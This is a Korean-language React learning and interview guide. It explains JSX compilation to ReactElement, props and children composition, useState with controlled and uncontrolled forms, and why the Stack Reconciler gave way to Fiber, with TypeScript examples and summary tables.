| **DOM 이벤트 전파 & 접근성 트리** | 이벤트는 `Capture(하강) → Target → Bubble(상승)` 3단계로 전파되며, 브라우저는 시각적 DOM과 별개로 시맨틱 태그·WAI-ARIA 기반 접근성 트리를 구축함 | 수천 개 항목마다 개별 리스너를 달아 메모리 누수 발생, 하위 노드의 `stopPropagation()` 남용으로 상위 위임·외부 클릭 감지 마비, `<div onClick>` 사용으로 키보드 접근성 상실 | 공통 상위 컨테이너 1곳에 이벤트 위임, `composedPath()` 기반 외부 클릭 판별, 인터랙션 요소는 `<button type="button">` 및 `role`·`aria-*` 준수 |
| **이벤트 루프 & 16.6ms 프레임 예산** | 단일 메인 스레드는 `Macrotask 1개 실행 → Microtask 큐 전량 소진 → VSync 렌더링` 순으로 회전하며, `MessageChannel`은 중첩 4ms 강제 지연 없이 다음 턴으로 양보함 | 대량 연산을 `Promise.resolve().then(...)` 재귀로 분할해 마이크로태스크 큐가 비지 않아 페인트와 사용자 입력이 멈추는 기아(Starvation) 장애 발생 | 동일 프레임 내 상태 병합은 `queueMicrotask`, 5ms 단위 타임 슬라이싱 양보는 `MessageChannel` 매크로태스크, 무거운 순수 연산은 Web Worker로 격리 |
| **렉시컬 클로저 & Object.is 동일성** | 함수 호출마다 독립된 렉시컬 환경 스냅샷이 생성되며, React는 깊은 비교(`O(n)`) 대신 `Object.is`로 원시값(`NaN` 동일, `+0`/`-0` 구분)과 객체 힙 주소를 `O(1)` 비교함 | `items.push()`처럼 기존 배열·객체를 직접 변이(Mutation)해 주소가 그대로 남으면 `Object.is(prev, next) === true`로 오판되어 화면 갱신이 누락됨 | 변경된 경로(Path)의 배열·객체만 얕게 복사하고 나머지는 기존 주소를 유지하는 구조적 공유(Structural Sharing)와 `Record<id, Entity>` 평탄화 적용 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 루프 안에서 `box.style.width`를 바꾼 뒤 `box.getBoundingClientRect()`를 읽으면 왜 성능이 급격히 떨어지나요?**
>   **A.** 브라우저는 DOM 쓰기를 모았다가 JS 실행 후 Layout을 한 번만 계산하려 하지만, 쓰기 직후 기하학 속성을 읽으면 최신 수치를 반환하기 위해 미뤄 둔 Layout을 즉시 강제 동기 실행(Layout Thrashing)하므로 Read 일괄 수행 후 Write를 모아서 처리해야 합니다.
> * **Q. 타임 슬라이싱 스케줄러가 `queueMicrotask`나 `setTimeout(fn, 0)` 대신 `MessageChannel`을 선택하는 이유는 무엇인가요?**
>   **A.** 마이크로태스크는 큐가 빌 때까지 브라우저 페인트를 막아 양보가 불가능하고 `setTimeout(fn, 0)`은 5회 이상 중첩 시 최소 4ms 지연이 강제되지만, `MessageChannel` 매크로태스크는 0ms 지연으로 다음 턴에 제어권을 넘겨 중간에 입력과 페인트를 끼워 넣을 수 있습니다.
> * **Q. React가 변경 감지에 `===`나 깊은 비교(Deep Equality) 대신 `Object.is` 참조 비교를 쓰는 이유는 무엇인가요?**
>   **A.** `Object.is`는 `NaN === NaN`을 `true`로 보정하고 `+0`과 `-0`을 구분해 무한 리렌더를 막아주며, 중첩 트리를 `O(n)`으로 순회하는 대신 힙 메모리 주소만 `O(1)`로 비교할 수 있어 불변 업데이트와 결합할 때 대규모 트리 비교 비용을 낮출 수 있습니다.

---

## 구획 2. 선언적 React 프리미티브와 Stack Reconciler의 한계 (`1.1 → 1.4`)

<a id="declarative-jsx-and-react-element"></a>
### `1.1` 명령형 DOM의 한계와 선언적 UI 값 객체 (`JSX` → `ReactElement`)

**인과 도입**
축 `0`에서 본 네이티브 DOM API만으로 복잡한 애플리케이션을 만들면, 상태가 하나 바뀔 때마다 "어느 DOM 노드의 텍스트를 바꾸고, 어떤 클래스를 빼고, 어떤 자식을 지울지"를 개발자가 **단계별 절차(명령형, Imperative)**로 직접 작성해야 합니다. 상태 개수가 `N`개로 늘어나면 가능한 상태 전이 경로가 `O(N^2)`으로 폭발해 화면과 실제 데이터가 어긋나는 버그를 막을 수 없게 됩니다.

**내부 동작과 불변식**
React는 이 문제를 **`UI = f(state)`**라는 선언적(Declarative) 모델로 전환합니다. 개발자는 "어떻게 DOM을 고칠지" 절차를 짜는 대신, **"현재 상태가 이러할 때 화면이 어떤 모습이어야 하는지"를 표현한 불변 값 객체**만 반환하고, 이전 모습과 새 모습의 차이를 계산해 실제 DOM에 반영하는 작업(Reconciliation)은 프레임워크 엔진에 위임합니다.

TypeScript 파일(`.tsx`) 안에서 작성하는 HTML 모양의 문법인 **JSX**는 브라우저가 직접 실행하는 문법도 아니고 템플릿 문자열도 아닙니다. TypeScript 컴파일러(또는 SWC/Babel)가 빌드 타임에 이를 일반 함수 호출인 **`_jsx(type, props, key)`**로 변환하며, 이 함수가 반환하는 평범한 불변 JS 객체가 바로 **`ReactElement`**입니다.

* **`type`:** 생성할 대상입니다. `'div'`, `'button'` 같은 문자열이면 브라우저 기본 DOM 태그(Host Component)를 뜻하고, `UserProfile` 같은 함수 참조이면 개발자가 정의한 함수 컴포넌트를 뜻합니다.
* **`props`:** 해당 요소에 전달할 읽기 전용 입력 데이터 객체입니다(자식 요소들은 `props.children`에 담깁니다).
* **`key`:** 형제 목록 중에서 이 요소의 고유 정체성을 식별하는 문자열/숫자입니다.
* **`$$typeof: Symbol.for('react.element')`:** 보안 불변식입니다. 만약 서버 API 응답 JSON에 공격자가 `{"type": "script", "props": {...}}` 같은 가짜 엘리먼트 객체를 심어 보내더라도, `JSON.parse()` 결과물에는 JS 고유 타입인 **`Symbol`이 절대 포함될 수 없으므로** React는 `$$typeof` 심볼이 없는 객체를 즉시 거부해 JSON 주입으로 가짜 엘리먼트가 렌더되는 경로를 막습니다. (특정 주입 경로를 막는 장치이지 XSS 일반을 막는 것은 아닙니다. 예: `javascript:` URL, `dangerouslySetInnerHTML`은 별도 방어가 필요합니다.)

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
프론트엔드 입문자가 가장 많이 오해하는 지점은 `<ChildComponent/>`라는 JSX 구문을 적는 순간 `ChildComponent` 함수가 그 자리에서 즉시 호출된다고 생각하는 것입니다. 실제로 JSX 평가는 `{ $$typeof, type: ChildComponent, props: {}, key: null }`이라는 **가벼운 명세서 객체 하나를 메모리에 생성**할 뿐이며, 그 함수를 언제 호출할지는 전적으로 React 엔진이 결정합니다.

```tsx
// 1. 개발자가 작성하는 JSX 코드 (.tsx)
export function GreetingBadge({ name }: { name: string }) {
  return (
    <div className="badge">
      <strong>Hello, {name}</strong>
    </div>
  );
}

// 2. TypeScript 컴파일러가 변환한 실제 런타임 코드 (개념 등가물)
import { jsx as _jsx } from 'react/jsx-runtime';

export function GreetingBadgeCompiled({ name }: { name: string }) {
  // DOM을 직접 만들지 않고, 중첩된 불변 평면 객체(ReactElement)만 즉시 반환함
  return _jsx('div', {
    className: 'badge',
    children: _jsx('strong', {
      children: ['Hello, ', name],
    }),
  });
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** JSX는 빌드 타임에 `_jsx()` 함수 호출로 컴파일되어 `{ $$typeof, type, key, props }` 구조의 불변 설명서 객체(`ReactElement`)를 생성하며, `$$typeof` 심볼을 통해 외부 JSON 객체 주입 XSS를 방어합니다.
> * **[선택 기준 / 트레이드오프]** HTML에서는 `class`와 `for`를 쓰지만 JSX는 JS 객체 프로퍼티 매핑 규약을 따르므로 `className`, `htmlFor`, 카멜케이스 이벤트명(`onClick`, `onChange`)을 사용합니다.
> * **[실무·코딩 체크리스트]** JSX 중괄호 `{expr}` 안에는 값으로 평가되는 **표현식(Expression)**만 들어갈 수 있으므로 `if`/`for` 문장(Statement) 대신 삼항 연산자(`cond ? <A/> : <B/>`)나 `array.map()`을 사용합니다. (`0 && <List/>`처럼 숫자 `0`을 좌항에 두면 화면에 숫자 `'0'`이 그대로 출력되므로 `count > 0 && <List/>`처럼 명시적 불리언으로 변환해야 합니다.)

---

<a id="readonly-props-children-and-mount"></a>
### `1.2` 컴포넌트 함수, 읽기 전용 `Props`·`children` 합성, 마운트 생명주기

**인과 도입**
`ReactElement`가 정적인 UI 조각을 묘사한다면, 화면을 재사용 가능한 모듈 단위로 쪼개고 데이터를 위에서 아래로 흘려보내는 단위는 **함수 컴포넌트(Function Component)**입니다. TypeScript 개발자에게 함수 컴포넌트는 **`Props` 인터페이스를 입력받아 `ReactElement`(또는 `null`)를 반환하는 일반 함수**입니다.

**내부 동작과 불변식**
컴포넌트 설계와 트리 생명주기는 세 가지 기본 계약 위에서 돌아갑니다.

1. **단방향 데이터 흐름과 `Props` 불변성:** 부모 컴포넌트는 자식에게 `Props` 객체를 통해 데이터를 내려보냅니다. 자식 컴포넌트 내부에서 전달받은 `props` 객체를 직접 수정하는 것은 엄격히 금지되며(읽기 전용), 자식이 부모의 상태를 바꿔야 할 때는 부모가 `Props`로 내려준 **콜백 함수(`onSave: (val: string) => void`)**를 호출해 역방향으로 알림을 보냅니다.
2. **`children` 슬롯 합성(Composition):** 태그 사이에 넣은 하위 JSX(`<Card><Header/></Card>`)는 자동으로 `Card` 컴포넌트의 `props.children`(타입 `ReactNode`)으로 전달됩니다. 백엔드의 의존성 주입(DI)과 똑같이, `Card`는 자기 안에 무엇이 들어올지 전혀 모른 채 외곽 테두리와 레이아웃 역할만 수행하고 실제 내부 콘텐츠는 외부에서 슬롯처럼 끼워 넣을 수 있습니다.
3. **루트 마운트와 3단계 생명주기:** `createRoot(containerDomNode)`로 브라우저의 실제 DOM 노드(보통 `<div id="root">`)를 React 루트 컨테이너로 지정하고 `root.render(<App/>)`를 호출하면 앱이 시작됩니다. 이후 각 컴포넌트 인스턴스는 화면에 처음 등장해 실제 DOM이 생성되는 **Mount(마운트)** → 상태나 Props가 바뀌어 함수가 다시 호출되는 **Update(리렌더)** → 화면에서 제거되어 DOM과 상태가 파괴되는 **Unmount(언마운트)**의 세 단계를 거칩니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
컴포넌트 함수를 대문자로 시작(`PanelShell`)하지 않고 소문자(`panelShell`)로 선언하면 JSX 컴파일러는 이를 커스텀 컴포넌트가 아니라 존재하지 않는 일반 HTML 태그(`'panelshell'`) 문자열로 처리해 버립니다. 또한 레이아웃 래퍼를 만들 때 필요한 모든 데이터를 일일이 `Props`로 받아 내부에서 고정 렌더링하기보다 `children: ReactNode`로 열어두면 재사용성과 뒤에서 배울 렌더링 격리 성능이 모두 높아집니다.

```tsx
import type { ReactNode } from 'react';
import { createRoot } from 'react-dom/client';

// Props 계약 정의: 읽기 전용 입력 데이터 + 역방향 이벤트 콜백 + children 슬롯
export interface DialogShellProps {
  readonly title: string;
  readonly isOpen: boolean;
  readonly onClose: () => void;
  readonly children: ReactNode;
}

export function DialogShell({ title, isOpen, onClose, children }: DialogShellProps) {
  // null을 반환하면 해당 위치에 아무런 DOM도 마운트하지 않음(기존 마운트된 자식은 언마운트)
  if (!isOpen) return null;

  return (
    <section role="dialog" aria-modal="true" aria-label={title}>
      <header>
        <h2>{title}</h2>
        <button type="button" onClick={onClose}>닫기</button>
      </header>
      <div>{children}</div>
    </section>
  );
}

// 애플리케이션 진입점: 실제 브라우저 DOM 컨테이너에 React 트리 마운트
export function bootstrapApp(rootElement: HTMLElement): void {
  const root = createRoot(rootElement);
  root.render(
    <DialogShell title="공지사항" isOpen={true} onClose={() => console.log('closed')}>
      <p>슬롯(children)으로 주입된 본문 콘텐츠입니다.</p>
    </DialogShell>,
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 함수 컴포넌트는 읽기 전용 `Props`를 받아 선언적 UI 트리를 반환하는 함수로 데이터는 위에서 아래로만 흐르며, `children`(`ReactNode`) 슬롯 합성을 통해 외곽 컨테이너와 내부 콘텐츠의 결합도를 분리합니다.
> * **[선택 기준 / 트레이드오프]** 여러 단계 아래 자식으로 데이터를 넘기기 위해 중간 컴포넌트들이 쓰지도 않는 Props를 계속 전달(Prop Drilling)해야 할 때는 먼저 `children` 합성으로 중간 단계를 건너뛸 수 있는지 검토합니다.
> * **[실무·코딩 체크리스트]** 조건부 렌더링에서 컴포넌트가 `null` 또는 `false`를 반환하면 화면에서 숨겨질 뿐 아니라 해당 서브트리가 **언마운트**되어 내부 상태까지 초기화된다는 점을 유의해야 합니다.

---

<a id="usestate-controlled-vs-uncontrolled"></a>
### `1.3` `useState` 표면 계약과 제어(Controlled) vs 비제어(Uncontrolled) 입력

**인과 도입**
일반 함수 안에 선언한 지역 변수(`let count = 0`)는 함수 실행이 끝나면 사라지고, 값을 증가시켜도 React는 화면을 다시 그려야 한다는 사실을 알지 못합니다. 컴포넌트가 여러 번의 렌더링 사이에서 값을 유지하고 변경 시 화면 갱신을 예약하려면 프레임워크가 관리하는 상태 저장소인 **`useState`**가 필요하며, 사용자 입력 태그(`<input>`, `<select>`)와 이 상태를 어떻게 연결할지 결정해야 합니다.

**내부 동작과 불변식**
`const [state, setState] = useState<T>(initialValue)`는 현재 렌더링 시점의 **읽기 전용 상태 스냅샷(`state`)**과 다음 상태를 예약하는 **디스패처 함수(`setState`)** 튜플을 반환합니다. (내부 연결 리스트 자료구조는 Part 3에서 깊게 해부하며, 여기서는 반드시 지켜야 할 3가지 표면 동작 계약을 확립합니다.)

1. **리렌더 예약과 스냅샷 불변성:** `setState(nextValue)`를 호출해도 **현재 실행 중인 함수 스코프의 `state` 변수 값이 그 자리에서 즉시 바뀌지 않습니다**. 대신 React에 리렌더링을 예약하고, 다음번에 컴포넌트 함수가 새로 호출될 때 비로소 갱신된 `state` 값이 새 렉시컬 환경에 전달됩니다.
2. **동일 값 조기 차단 (`Object.is`):** `setState`에 넘긴 값이 직전 상태와 `Object.is(prev, next) === true`이면 React는 리렌더링 자체를 예약하지 않고 무시합니다.
3. **지연 초기화 (Lazy Initialization):** 초기값 계산 비용이 클 때 `useState(computeHeavyInitial())`처럼 함수 호출 결과를 바로 넣으면 매 리렌더마다 이 함수가 헛되이 실행된 뒤 버려집니다. 대신 **`useState(() => computeHeavyInitial())`**처럼 초기화 함수 자체를 넘기면 최초 마운트 시 딱 1번만 실행됩니다.

한편 `<input>` 같은 HTML 폼 요소는 원래 브라우저 DOM 노드 자체가 내부에 현재 입력 텍스트 상태를 가지고 있습니다. 이를 다루는 두 가지 아키텍처 모드가 **제어(Controlled)**와 **비제어(Uncontrolled)**입니다.

| 구분 | 제어 컴포넌트 (Controlled Component) | 비제어 컴포넌트 (Uncontrolled Component) |
| :--- | :--- | :--- |
| **단일 진실 공급원** | **React `state`** (`value={text}`로 강제 고정) | **브라우저 실제 DOM 노드** (`defaultValue`만 초기 전달) |
| **갱신 메커니즘** | 키 입력마다 `onChange` → `setText(e.target.value)` → 리렌더로 화면 반영 | 브라우저가 자체 처리하고, 제출 시점(`onSubmit`)에 `FormData`로 일괄 추출 |
| **적합한 사용처** | 실시간 검색어 필터링, 입력 즉시 포맷팅·유효성 검사, 버튼 활성화 연동 | 대용량 폼 단순 제출, 파일 업로드(`<input type="file">`), 서버 액션 `<form>` 연동 |

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무와 라이브 코딩에서 흔히 터지는 실수는 처음에 `useState<string | undefined>(undefined)`로 시작해 `<input value={text} />`에 `undefined`를 넘겼다가, 첫 타이핑 순간 문자열(`'a'`)을 넘기는 것입니다. React는 초기 `value === undefined`를 **비제어 모드**로 인식했다가 갑자기 **제어 모드**로 바뀌었다며 런타임 경고를 띄우고 입력 동작이 꼬이므로, 제어 입력창의 초기값은 반드시 빈 문자열(`''`)로 고정해야 합니다.

```tsx
import { useState, type ChangeEvent, type FormEvent } from 'react';

// 1. 제어 컴포넌트(Controlled): 타이핑할 때마다 실시간 검증 및 UI 동기화
export function UsernameControlledInput() {
  const [username, setUsername] = useState(''); // 반드시 ''로 초기화 (undefined 금지)
  const isValid = username.length >= 3 && /^[a-z0-9_]+$/.test(username);

  function handleChange(e: ChangeEvent<HTMLInputElement>) {
    // 입력값을 소문자로 정규화해 React state가 화면 표시값을 100% 통제
    setUsername(e.target.value.toLowerCase());
  }

  return (
    <div>
      <input
        type="text"
        value={username}
        onChange={handleChange}
        placeholder="영문 소문자·숫자 3자 이상"
        aria-invalid={username.length > 0 && !isValid}
      />
      <button type="button" disabled={!isValid}>중복 확인</button>
    </div>
  );
}

// 2. 비제어 폼(Uncontrolled): 타이핑 중 리렌더링 0회, 제출 시점에 FormData로 표준 추출
export function LoginUncontrolledForm({
  onLogin,
}: {
  onLogin: (email: string, password: string) => void;
}) {
  function handleSubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault(); // 브라우저의 기본 페이지 새로고침 제출 차단
    const formData = new FormData(e.currentTarget);
    const email = String(formData.get('email') ?? '');
    const password = String(formData.get('password') ?? '');
    onLogin(email, password);
  }

  return (
    <form onSubmit={handleSubmit}>
      <input name="email" type="email" defaultValue="" required />
      <input name="password" type="password" defaultValue="" required />
      <button type="submit">로그인</button>
    </form>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `useState`는 렌더링 간 값을 보존하고 `Object.is` 기준 변경 시 새 스냅샷으로 리렌더링을 예약하며, 폼 입력은 실시간 UI 연동이 필요하면 React 상태가 주도하는 제어 컴포넌트를, 제출 시 일괄 수집만 필요하면 DOM이 주도하는 비제어(`FormData`) 방식을 선택합니다.
> * **[선택 기준 / 트레이드오프]** 제어 컴포넌트는 즉각적인 값 가공과 검증이 쉽지만 타이핑마다 컴포넌트가 리렌더링되고, 비제어 컴포넌트는 타이핑 중 리렌더 비용이 `0`이지만 실시간 조건부 UI 제어가 어렵습니다.
> * **[실무·코딩 체크리스트]** `setCount(count + 1); console.log(count);`를 실행하면 `console.log`에는 여전히 **이전 `count` 값**이 찍힙니다—현재 함수 호출의 클로저 상수는 절대 변하지 않기 때문입니다.

---

<a id="stack-reconciler-bottleneck"></a>
### `1.4` 일회용 설명서(`ReactElement`)의 한계와 구형 Stack Reconciler의 병목

**인과 도입**
이제 선언적 UI를 구성하는 재료(`ReactElement`, 함수 컴포넌트, `useState`)가 모두 모였습니다. 마지막으로 짚어야 할 질문은 **"왜 `ReactElement` 트리만으로는 현대의 대규모 프론트엔드 앱을 돌릴 수 없으며, 왜 초기 React 엔진을 완전히 갈아엎은 Fiber 아키텍처가 탄생했는가?"**입니다.

**내부 동작과 불변식**
`ReactElement`와 초기 React(15 버전 이하)의 **Stack Reconciler**는 두 가지 근본적인 구조적 한계를 안고 있었습니다.

1. **영속 인스턴스의 부재:** 컴포넌트가 반환하는 `ReactElement`는 매 렌더링마다 새로 만들어지고 비교 직후 버려지는 **일회용 값 객체**입니다. 따라서 `useState` 상태 값, 실제 브라우저 DOM 노드 포인터, 미처리 업데이트 큐를 렌더링 사이사이에 영구 보관할 별도의 **내부 상태 노드(Internal Instance)**가 반드시 필요합니다.
2. **네이티브 콜 스택 재귀 순회의 중단 불가능성:** 구형 Stack Reconciler는 루트 컴포넌트부터 말단 자식까지 **JavaScript 엔진의 함수 호출 스택(Call Stack)을 이용한 동기 재귀 호출**로 트리를 순회하며 비교와 DOM 수정을 동시에 진행했습니다. 문제는 JS 엔진의 콜 스택은 한 번 재귀 깊숙이 들어가면 개발자가 임의로 "여기서 잠깐 멈추고 현재 호출 프레임을 메모리에 얼려둔 뒤, 급한 키보드 입력부터 먼저 처리하고 이어서 돌자"라고 제어할 수 없다는 점입니다.

결국 트리에 노드가 3,000개 있으면 콜 스택에 재귀 프레임이 쌓인 채 3,000개를 끝까지 다 순회하기 전까지는 절대 메인 스레드를 브라우저에 돌려줄 수 없었고, 축 `0.3`에서 본 **16.6ms 프레임 예산**이 무너지며 화면 멈춤과 입력 지연이 발생했습니다.

**실무 장애 시나리오 & 코드 레퍼런스**
아래 코드는 구형 동기 재귀 마운터의 축소판입니다. 트리 규모가 커져 순회에 80ms가 걸릴 경우, 그 80ms 내내 콜 스택이 점유되어 사용자가 제어 `<input>`에 글자를 타이핑해도 `onChange` 이벤트와 브라우저 페인트가 전부 블로킹되는 구조적 한계가 그대로 드러납니다.

```typescript
export interface SimpleElement {
  readonly type: string | ((props: Record<string, unknown>) => SimpleElement | null);
  readonly props: Record<string, unknown>;
}

// 구형 Stack Reconciler 모델: JS 네이티브 콜 스택 재귀에 묶여 중간 양보(Yield) 불가능
export function mountSyncRecursive(element: SimpleElement): Node {
  // 1. 함수 컴포넌트면 즉시 호출해 하위 엘리먼트 평가
  if (typeof element.type === 'function') {
    const childElement = element.type(element.props);
    return childElement
      ? mountSyncRecursive(childElement)
      : document.createComment('empty');
  }

  // 2. 호스트 태그면 실제 DOM 생성 후 자식들을 끝까지 재귀 마운트
  const domNode = document.createElement(element.type);
  const children = (element.props.children as readonly SimpleElement[] | undefined) ?? [];

  for (const child of children) {
    // 자식이 수천 개여도 콜 스택이 모두 해소될 때까지 메인 스레드 독점 (16.6ms 예산 초과)
    domNode.appendChild(mountSyncRecursive(child));
  }
  return domNode;
}
```

이 한계를 돌파하려면 **언어 엔진의 콜 스택 재귀를 버리고, 각 컴포넌트 작업 단위를 힙 메모리의 연결 리스트 노드로 직접 만들어 언제든 루프를 멈추고 재개할 수 있는 가상 스택 프레임 아키텍처**가 필요합니다. 이것이 바로 다음 Part 2에서 본격적으로 해부할 **React Fiber**입니다.

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `ReactElement`는 영속 상태를 담을 수 없는 일회용 명세 객체이며, 이를 JS 네이티브 콜 스택 위에서 재귀 순회하던 Stack Reconciler는 작업 도중 메인 스레드를 브라우저에 양보할 수 없어 대규모 트리 갱신 시 프레임 드랍과 입력 지연을 유발했습니다.
> * **[선택 기준 / 트레이드오프]** 동기 재귀 순회는 구현이 단순하고 별도의 포인터 메모리가 들지 않으나, 대화형 앱에서 사용자 입력 우선순위가 백그라운드 렌더링을 선점(Preemption)하는 것이 원천 불가능합니다.
> * **[실무·코딩 체크리스트]** "가상 DOM(Virtual DOM)"이라고 통칭할 때 일회용 값 객체인 `ReactElement`와 영속 상태·작업 단위인 `FiberNode`를 명확히 구분해 답변하는 것이 시니어급 기술 면접의 첫 번째 변별점입니다.

---

### 구획 2 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **JSX 컴파일 & ReactElement 보안** | JSX는 빌드 타임에 `_jsx(type, props, key)` 호출로 변환되어 `{ $$typeof, type, key, props }` 구조의 불변 명세 객체를 반환하며, `$$typeof`는 `Symbol.for('react.element')`를 가짐 | 외부 JSON 응답에 가짜 `{ type, props }` 객체를 심어 렌더링하려는 주입 공격 시도, 또는 `{0 && <List/>}`처럼 숫자 `0`이 평가되어 화면에 `'0'`이 그대로 노출되는 버그 | `JSON.parse()`로 생성할 수 없는 `Symbol` 기반 `$$typeof` 검증으로 JSON 객체 주입을 차단하고, 조건부 렌더링은 `count > 0 && <List/>`처럼 명시적 불리언이나 삼항 연산자 사용 |
| **컴포넌트 함수 & children 합성** | 함수 컴포넌트는 읽기 전용 `Props`를 받아 `ReactElement \| null`을 반환하며, 태그 사이 하위 트리는 `props.children`(`ReactNode`) 슬롯으로 주입되어 `Mount → Update → Unmount`를 거침 | 컴포넌트 이름을 소문자로 선언해 일반 HTML 문자열 태그로 오인되거나, `isOpen === false`일 때 `null`을 반환해 모달 내부 로컬 상태가 예상치 못하게 초기화(Unmount)됨 | 컴포넌트명은 PascalCase로 선언하고, 중간 계층의 Prop Drilling은 `children` 슬롯 합성으로 우회하며, 상태 보존이 필요하면 `null` 반환 대신 가시성 제어 전략 분리 |
| **useState 계약 & 제어/비제어 폼** | `setState`는 현재 스코프의 스냅샷을 바꾸지 않고 다음 렌더를 예약하며 `Object.is` 동일 값은 무시함; 제어 입력은 React `state`가, 비제어 입력은 DOM 노드와 `FormData`가 진실 공급원을 맡음 | `useState<string \| undefined>(undefined)`로 `<input value={text} />`를 시작해 비제어에서 제어 모드로 전환되는 경고 발생, 또는 `setCount(count + 1)` 직후 같은 스코프에서 갱신된 값을 기대하는 오판 | 제어 `<input>` 초기값은 `''`로 고정하고, 무거운 초기값은 `useState(() => compute())` 지연 초기화 함수를 넘기며, 단순 제출 폼은 비제어(`FormData`)로 리렌더 비용 제거 |
| **ReactElement 한계 & Stack Reconciler** | `ReactElement`는 매 렌더마다 재생성되는 일회용 값 객체이며, React 15 이하 Stack Reconciler는 JS 네이티브 콜 스택 재귀 순회로 비교와 DOM 갱신을 동기 실행함 | 노드 수천 개를 갱신할 때 콜 스택이 완전히 빌 때까지 메인 스레드를 독점해 16.6ms 프레임 예산을 초과하고 키보드 입력·페인트가 통째로 블로킹됨 | 영속 상태와 작업 포인터를 힙 노드에 분리 보관하는 가상 스택 프레임(Fiber) 아키텍처로 전환하여 작업 단위별 중단·재개를 허용함 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. `ReactElement`의 `$$typeof: Symbol.for('react.element')` 필드는 어떤 보안 위협을 막고, 어떤 한계가 있나요?**
>   **A.** 서버 JSON 응답에 공격자가 `{ type: 'script', props: ... }` 형태의 가짜 엘리먼트를 심더라도 `JSON.parse()` 결과에는 `Symbol` 타입이 존재할 수 없으므로 React가 이를 거부해 JSON 주입 경로를 차단하지만, `javascript:` URL이나 `dangerouslySetInnerHTML` 같은 XSS 경로는 별도로 방어해야 합니다.
> * **Q. 제어(Controlled) 입력과 비제어(Uncontrolled) 입력을 나누는 아키텍처 선택 기준은 무엇인가요?**
>   **A.** 타이핑마다 즉시 값을 정규화·검증하거나 다른 UI 버튼 상태를 실시간 연동해야 하면 React 상태가 주도하는 제어 컴포넌트를 선택하고, 파일 입력(`<input type="file">`)이나 제출 시점에만 일괄 수집하면 되는 대용량 폼은 타이핑 중 리렌더 비용이 0인 비제어(`FormData`) 방식을 선택합니다.
> * **Q. 구형 Stack Reconciler가 대규모 트리 업데이트에서 입력 지연을 피할 수 없었던 근본적 이유는 무엇인가요?**
>   **A.** 컴포넌트 트리 순회를 JS 엔진의 네이티브 콜 스택 재귀에 의존했기 때문에 수천 개 노드를 순회하는 도중 실행 컨텍스트를 메모리에 멈춰 두고 긴급한 사용자 입력부터 처리한 뒤 이어서 재개하는 선점(Preemption)이 원천적으로 불가능했습니다.

---

# Part 2. Fiber 재조정 엔진과 동시성 스케줄링 (축 2)

## 구획 3. Fiber 아키텍처, 재조정(Reconciliation), 동시성 스케줄링 (`2.1 → 2.4`)

<a id="fiber-linked-list-and-double-buffering"></a>
### `2.1` Fiber 연결 리스트(`child` / `sibling` / `return`) WorkLoop와 Double Buffering

**인과 도입**
Part 1의 마지막(`1.4`)에서 확인했듯, 일회용 값 객체인 `ReactElement`만으로는 렌더링 간 상태를 보존할 수 없고, JS 엔진의 네이티브 콜 스택에 의존하는 재귀 순회(Stack Reconciler)는 도중에 실행을 멈추고 브라우저에 메인 스레드를 양보할 수 없습니다. 16.6ms 프레임 예산 안에서 작업을 5ms 단위로 끊었다가 정확히 멈춘 지점부터 이어가려면, 언어 엔진의 콜 스택 대신 **각 컴포넌트 작업 단위를 힙 메모리의 객체(가상 스택 프레임)로 직접 구현하고 포인터로 연결**해야 하는데, 이 구조가 **React Fiber**입니다.

**내부 동작과 불변식**
`ReactElement`가 "화면이 어떤 모습이어야 하는가"를 적은 불변 설계도라면, **`FiberNode`**는 마운트 시 생성되어 언마운트될 때까지 살아남는 **영속적인 상태 컨테이너이자 최소 작업 단위(Unit of Work)**입니다. Fiber 엔진은 다음 두 가지 핵심 자료구조 불변식으로 동작합니다.

1. **3-포인터 단일 연결 리스트와 비재귀 WorkLoop:**
   일반적인 트리처럼 자식 배열(`children: Node[]`)을 두고 `for`문으로 재귀 호출하면 부모 함수의 실행 컨텍스트가 콜 스택에 묶입니다. 대신 모든 `FiberNode`는 단 세 개의 방향 포인터만 가집니다.
   * **`child`:** 자신의 첫 번째 자식 Fiber를 가리킵니다.
   * **`sibling`:** 자신의 바로 오른쪽 형제 Fiber를 가리킵니다.
   * **`return`:** 자식 작업이 모두 끝난 뒤 실행 흐름이 복귀할 부모 Fiber를 가리킵니다(콜 스택의 반환 주소 역할).

   이 연결 구조 덕분에 React는 재귀 호출 없이 전역 포인터 변수 **`workInProgress`** 딱 하나만 기억하면 됩니다. `workLoopConcurrent` 루프는 매 단계마다 시간 예산 소진 여부(`shouldYield()`)를 확인하며, 여유가 있으면 `beginWork`로 첫 자식(`child`)을 따라 리프 노드까지 깊이 우선 하강하고, 더 내려갈 자식이 없으면 `completeWork`를 수행하며 형제(`sibling`)로 이동하거나 부모(`return`)로 복귀합니다. 중간에 급한 브라우저 이벤트가 발생해 루프를 빠져나오더라도 `workInProgress` 포인터가 다음 처리할 노드를 그대로 가리키고 있으므로 언제든 이어서 재개할 수 있습니다.

2. **Double Buffering (`current` ↔ `workInProgress` 포인터 스왑):**
   작업을 여러 프레임에 걸쳐 나누어 계산할 때 백그라운드의 미완성 결과가 실제 화면에 조금이라도 노출되면 UI가 찢어져 보입니다. 이를 막기 위해 React는 그래픽스 엔진의 **더블 버퍼링(Double Buffering)** 기법을 사용합니다.
   * **`current` 트리:** 현재 사용자 모니터 화면(실제 DOM)에 렌더링되어 있는 완료된 Fiber 트리입니다.
   * **`workInProgress` 트리:** 상태 변경이 발생했을 때 메모리 뒤편(오프스크린)에서 새로 조립 중인 작업용 Fiber 트리입니다.
